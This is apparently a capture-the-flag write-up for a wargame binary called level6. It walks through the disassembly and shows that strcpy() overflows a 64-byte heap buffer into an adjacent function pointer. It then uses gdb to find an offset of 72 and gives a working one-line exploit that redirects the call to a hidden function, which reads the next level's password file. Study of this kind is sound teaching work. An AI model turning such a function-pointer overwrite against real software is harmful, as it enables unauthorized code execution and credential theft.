# Assembly Analysis for level6

## 1. `main` Function — A Function Pointer Overwritten via `strcpy()`

```assembly
0x0804847c <+0>:    push   ebp
0x0804847d <+1>:    mov    ebp,esp
0x0804847f <+3>:    and    esp,0xfffffff0
0x08048482 <+6>:    sub    esp,0x20
0x08048485 <+9>:    mov    DWORD PTR [esp],0x40
0x0804848c <+16>:   call   0x8048350 <malloc@plt>
0x08048491 <+21>:   mov    DWORD PTR [esp+0x1c],eax
0x08048495 <+25>:   mov    DWORD PTR [esp],0x4
0x0804849c <+32>:   call   0x8048350 <malloc@plt>
0x080484a1 <+37>:   mov    DWORD PTR [esp+0x18],eax
0x080484a5 <+41>:   mov    edx,0x8048468
0x080484aa <+46>:   mov    eax,DWORD PTR [esp+0x18]
0x080484ae <+50>:   mov    DWORD PTR [eax],edx
0x080484b0 <+52>:   mov    eax,DWORD PTR [ebp+0xc]
0x080484b3 <+55>:   add    eax,0x4
0x080484b6 <+58>:   mov    eax,DWORD PTR [eax]
0x080484b8 <+60>:   mov    edx,eax
0x080484ba <+62>:   mov    eax,DWORD PTR [esp+0x1c]
0x080484be <+66>:   mov    DWORD PTR [esp+0x4],edx
0x080484c2 <+70>:   mov    DWORD PTR [esp],eax
0x080484c5 <+73>:   call   0x8048340 <strcpy@plt>
0x080484ca <+78>:   mov    eax,DWORD PTR [esp+0x18]
0x080484ce <+82>:   mov    eax,DWORD PTR [eax]
0x080484d0 <+84>:   call   eax
0x080484d2 <+86>:   leave
0x080484d3 <+87>:   ret
```

Step by step:

1. **`malloc(0x40)`** — allocates a 64-byte buffer (will hold `argv[1]`'s
   string via `strcpy()`).
2. **`malloc(0x4)`** — allocates a separate 4-byte block.
3. **`mov edx,0x8048468`** / **`mov [eax],edx`** — the address of a function
   named `m` (`0x8048468`) is stored into that 4-byte block. This block acts
   as a **function pointer**.
4. **`strcpy(buf64, argv[1])`** — copies `argv[1]` into the 64-byte buffer
   **with no length check** — a classic overflow primitive, just like
   `gets()` in earlier levels.
5. **`call eax`** — the value currently stored in the 4-byte function-pointer
   block is read and **called directly as a function**.

- Since `strcpy()` has no bounds checking, overflowing the 64-byte buffer can
  reach and overwrite the adjacent function-pointer block. Whatever address
  ends up there is what gets executed by `call eax`.
- **Goal:** overwrite the function pointer so it points to a different
  function than the default `m`.

## 2. The Default Target: `m`

```assembly
0x08048468 <+0>:    push   ebp
0x08048469 <+1>:    mov    ebp,esp
0x0804846b <+3>:    sub    esp,0x18
0x0804846e <+6>:    mov    DWORD PTR [esp],0x80485d1
0x08048475 <+13>:   call   0x8048360 <puts@plt>
0x0804847a <+18>:   leave
0x0804847b <+19>:   ret
```

- `m` just calls `puts()` with a fixed message — this is what runs normally
  (matches the `"Nope"` output seen when testing with a harmless argument).

## 3. A Hidden Target: `n`

```text
(gdb) info function
...
0x08048454  n     <-- never called anywhere in the program
0x08048468  m
```

```assembly
0x08048454 <+0>:    push   ebp
0x08048455 <+1>:    mov    ebp,esp
0x08048457 <+3>:    sub    esp,0x18
0x0804845a <+6>:    mov    DWORD PTR [esp],0x80485b0
0x08048461 <+13>:   call   0x8048370 <system@plt>
0x08048466 <+18>:   leave
0x08048467 <+19>:   ret
```

```text
(gdb) x/s 0x80485b0
0x80485b0: "/bin/cat /home/user/level7/.pass"
```

- `n` calls `system("/bin/cat /home/user/level7/.pass")` — directly printing
  the next level's password.
- **Goal, concretely:** overwrite the function pointer with the address of
  `n` instead of `m`.

## 4. Finding the Offset With `strcpy()`

```text
$ gdb level6
(gdb) r 'AAAABBBBCCCCDDDD...zzzz'
Program received signal SIGSEGV, Segmentation fault.
0x53535353 in ?? ()
```

- A unique 4-byte-per-letter pattern was passed as `argv[1]`.
- The crash address `0x53535353` corresponds to `"SSSS"`, pinpointing where
  in the pattern the function pointer's value came from.

```text
$ ./get_offset.py 53
S => offset = 72
```

- The function pointer sits at **offset 72** in the input buffer.

## 5. Building the Exploit

```text
$ ./level6 $(python -c 'print "B"*72+"\x54\x84\x04\x08"')
```

- `"B"*72` — padding up to the function pointer's position.
- `"\x54\x84\x04\x08"` — address of `n` (`0x08048454`), little-endian.
- The overflow overwrites the function-pointer block with `n`'s address.
  When `main` executes `call eax`, it calls `n` instead of `m`.

## Conclusion

`level6` stores a function pointer (initially pointing to the harmless `m`)
right next to a fixed-size buffer filled via `strcpy()`, which performs no
bounds checking. By overflowing that buffer with exactly 72 padding bytes
followed by the address of the hidden `n` function, the function pointer is
redirected. The subsequent indirect call (`call eax`) then executes `n`,
which runs `system("/bin/cat /home/user/level7/.pass")`, revealing the
`level7` password directly.

**Exploit:**
```bash
./level6 $(python -c 'print "B"*72+"\x54\x84\x04\x08"')
```
